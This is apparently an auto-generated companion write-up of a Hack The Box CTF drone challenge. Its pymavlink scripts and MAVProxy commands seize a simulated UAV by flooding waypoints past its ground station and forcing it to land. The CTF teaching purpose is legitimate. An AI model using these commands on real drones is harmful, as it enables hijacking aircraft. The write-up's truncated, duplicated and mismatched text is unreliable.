# Synopsis (!)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-358917C4C6153AE8`
> Repository: hackthebox/business-ctf-2025
> Original path: hardware/SkyRecon/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/hardware/SkyRecon/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Sky Recon 30th Apr 2025 Prepared By: 0xSn4k3000 Challenge Author(s): 0xSn4k3000 Difficulty: medium

## Concept

Sky Recon 30th Apr 2025 Prepared By: 0xSn4k3000 Challenge Author(s): 0xSn4k3000 Difficulty: medium

## Objective

Reproduce the documented solution for Synopsis (!) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Knowledge of mavlink protocol
- Knowledge of programming drones
- Basics knowledge of flying drones

## Tools

python

## Phases

### analysis: Connecting to the Drone

This function uses the pymavlink library to establish a TCP connection to a drone via a specified IP address and port (e.g., "tcp:{target_ip}:5760"). It creates a MAVLink connection using mavutil.mavlink_connection, then waits for a heartbeat message—an automatic signal sent periodically by MAVLink devices to indicate they are active and responsive. Receiving this heartbeat confirms that the drone is connected and ready for communication. Once received, the function prints the system and compon

```python
from pymavlink import mavutil

def connect_to_vehicle():
    print("Connecting to vehicle...")
    vehicle = mavutil.mavlink_connection("tcp:IP:PORT")
    vehicle.wait_heartbeat()
    print(f"Heartbeat from system (system {vehicle.target_system} component {vehicle.target_component})")
    return vehicle
```

**Expected:** returns the connection object for further MAVLink interaction.

### analysis: Send waypoint

This calls the mission_item_send method on the vehicle's MAVLink connection to send the waypoint command vehicle.target_system and vehicle.target_component specify which system and component on the drone should receive this command 0 is the sequence number of the waypoint (position in the mission) MAV_FRAME_GLOBAL_RELATIVE_ALT specifies that coordinates are global (lat/lon) and altitude is relative to the home position MAV_CMD_NAV_WAYPOINT is the MAVLink command type for a simple waypoint 2 indi

```python
def send_waypoint(vehicle, lat, lon, alt):
    print(f"Sending waypoint: {lat:.6f}, {lon:.6f}, {alt}m")
    vehicle.mav.mission_item_send(
        vehicle.target_system,
        vehicle.target_component,
        0,  # seq
        mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT,
        mavutil.mavlink.MAV_CMD_NAV_WAYPOINT,
        2,  # current - set to current waypoint
        1,  # autocontinue
        0, 0, 0, 0,  # param1-4
        lat, lon, alt
    )
```

**Expected:** returns after a short while.

### analysis: Send waypoint (command 2)

This calls the mission_item_send method on the vehicle's MAVLink connection to send the waypoint command vehicle.target_system and vehicle.target_component specify which system and component on the drone should receive this command 0 is the sequence number of the waypoint (position in the mission) MAV_FRAME_GLOBAL_RELATIVE_ALT specifies that coordinates are global (lat/lon) and altitude is relative to the home position MAV_CMD_NAV_WAYPOINT is the MAVLink command type for a simple waypoint 2 indi

```python
lon = 149.165771
lat = -35.36276
alt = 90

send_waypoint(uav, lat=lat, lon=lon, alt=alt)
```

**Expected:** returns after a short while.

### analysis: Send waypoint (command 3)

This calls the mission_item_send method on the vehicle's MAVLink connection to send the waypoint command vehicle.target_system and vehicle.target_component specify which system and component on the drone should receive this command 0 is the sequence number of the waypoint (position in the mission) MAV_FRAME_GLOBAL_RELATIVE_ALT specifies that coordinates are global (lat/lon) and altitude is relative to the home position MAV_CMD_NAV_WAYPOINT is the MAVLink command type for a simple waypoint 2 indi

```python
lon = 149.165771
lat = -35.36276
alt = 90

while True:
    send_waypoint(uav, lat=lat, lon=lon, alt=alt)
    sleep(2)
```

**Expected:** returns after a short while.

### analysis: Step 3: Landing the Drone

Once we reach the base, we'll need to land the drone there. When entering the base area, you'll notice there's no longer any resistance from the GCS. This is likely due to the jammer, which disrupts communication and prevents the GCS from overriding our commands. Even if you stop sending waypoints, the drone will hover steadily in place. So it's time to land the drone. By simply switching the flight mode to LAND, the system will automatically handle the landing procedure.

```python
def land(vehicle):
    vehicle.mav.set_mode_send(
        vehicle.target_system,
        mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
        vehicle.mode_mapping()["LAND"]
    )
```

### analysis: Retrieving the Current Position

This function listens for a MAVLink message of type GLOBAL_POSITION_INT, which contains GPS coordinates and altitude data. type="GLOBAL_POSITION_INT": Specifies the message type for position data. blocking=True: The function will wait until a matching message is received. timeout=3: If no message arrives within 3 seconds, the function returns None. Extracting and Converting Position Data The raw MAVLink values must be converted to standard units: Latitude (lat) → msg.lat / 1e7 MAVLink stores lat

```python
def get_current_position(vehicle):
    print(f"Trying to get position from GLOBAL_POSITION_INT...")
    msg = vehicle.recv_match(type="GLOBAL_POSITION_INT", blocking=True, timeout=3)
    if msg:
        print(f"Received GLOBAL_POSITION_INT message")

        lat = msg.lat / 1e7
        lon = msg.lon / 1e7
        alt = msg.relative_alt / 1000.0
        return lat, lon, alt
```

**Expected:** returns None.

### analysis: Requesting Position Data Stream

Before calling get_current_position(), we need to ensure that the drone is actively sending position data. This is done using the following function: This function sends a request to begin transmitting position updates at a frequency of 10 Hz. After a brief delay to allow the stream to initialize, it then calls get_current_position() to retrieve the latest position data.

```python
def request_position_data(vehicle):
    print("Explicitly requesting position data...")
    # Send a request for position information
    vehicle.mav.request_data_stream_send(
        vehicle.target_system,
        vehicle.target_component,
        mavutil.mavlink.MAV_DATA_STREAM_POSITION,
        10,  # 10 Hz update rate
        1    # Start sending
    )
    # Wait a moment for data to start flowing
    sleep(1)
    # Now try to get position
    return get_current_position(vehicle)
```

### analysis: Checking If the Drone Has Reached the Base

Now that we have a working function to retrieve the drone's current position, we can use it to determine whether the drone is within the base area. The exact coordinates of the base are approximately (-35.3628163, 149.1640651). For simplicity, we can define the surrounding base area as approximately (-35.362, 149.164). To perform a basic proximity check, we can truncate the current GPS coordinates and compare them to this reference point. This allows us to implement a lightweight function that c

```python
def positions_close(lat1, lon1, lat2, lon2, decimal_places=3):

    def truncate(f, n):
        factor = 10.0 ** n
        return math.trunc(f * factor) / factor

    return truncate(lat1, decimal_places) == truncate(lat2, decimal_places) and \
           truncate(lon1, decimal_places) == truncate(lon2, decimal_places)
```

**Expected:** revealed on the web page.

### analysis: Checking If the Drone Has Reached the Base (command 2)

Now that we have a working function to retrieve the drone's current position, we can use it to determine whether the drone is within the base area. The exact coordinates of the base are approximately (-35.3628163, 149.1640651). For simplicity, we can define the surrounding base area as approximately (-35.362, 149.164). To perform a basic proximity check, we can truncate the current GPS coordinates and compare them to this reference point. This allows us to implement a lightweight function that c

```python
lon = 149.165771
lat = -35.36276
alt = 90

cur_lat, cur_lon, cur_alt = request_position_data(uav)
print(f"[+] Current location: {cur_lat}, {cur_lon}")

if cur_lon != None and cur_lat != None:
    print("[*] Checking if reached the base...")
    if positions_close(cur_lat, cur_lon, lat, lon):
        print("[+] Reached target")
        print("Landing...")
        land(uav)
        break
```

**Expected:** revealed on the web page.

### analysis: Handling Special Cases

In some situations, the MAVLink data stream may experience delays or fail to transmit timely updates. If you’re unable to retrieve the current GPS location when the UAV is near the base, you can still proceed with landing by either: Running a simple script that directly calls the land() function, or Manually switching the UAV to LAND mode using MAVProxy Ground Control Station (GCS). Since we already have a land() function in our code, let’s explore the second option for manual control. First, st

```bash
mavproxy.py --master=tcp:IP:PORT
```

**Fallback:** If you’re unable to retrieve the current GPS location when the UAV is near the base, you can still proceed with landing by either: Running a simple script that directly calls the land() function, or Manually switching the UAV to LAND mode using MAVProxy Ground Control Station (GCS).

### analysis: Handling Special Cases (command 2)

In some situations, the MAVLink data stream may experience delays or fail to transmit timely updates. If you’re unable to retrieve the current GPS location when the UAV is near the base, you can still proceed with landing by either: Running a simple script that directly calls the land() function, or Manually switching the UAV to LAND mode using MAVProxy Ground Control Station (GCS). Since we already have a land() function in our code, let’s explore the second option for manual control. First, st

```bash
GUIDED> mode land
GUIDED> Got COMMAND_ACK: DO_SET_MODE: ACCEPTED
LAND> Mode LAND
```

**Fallback:** If you’re unable to retrieve the current GPS location when the UAV is near the base, you can still proceed with landing by either: Running a simple script that directly calls the land() function, or Manually switching the UAV to LAND mode using MAVProxy Ground Control Station (GCS).

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `hardware/SkyRecon/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/hardware/SkyRecon/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
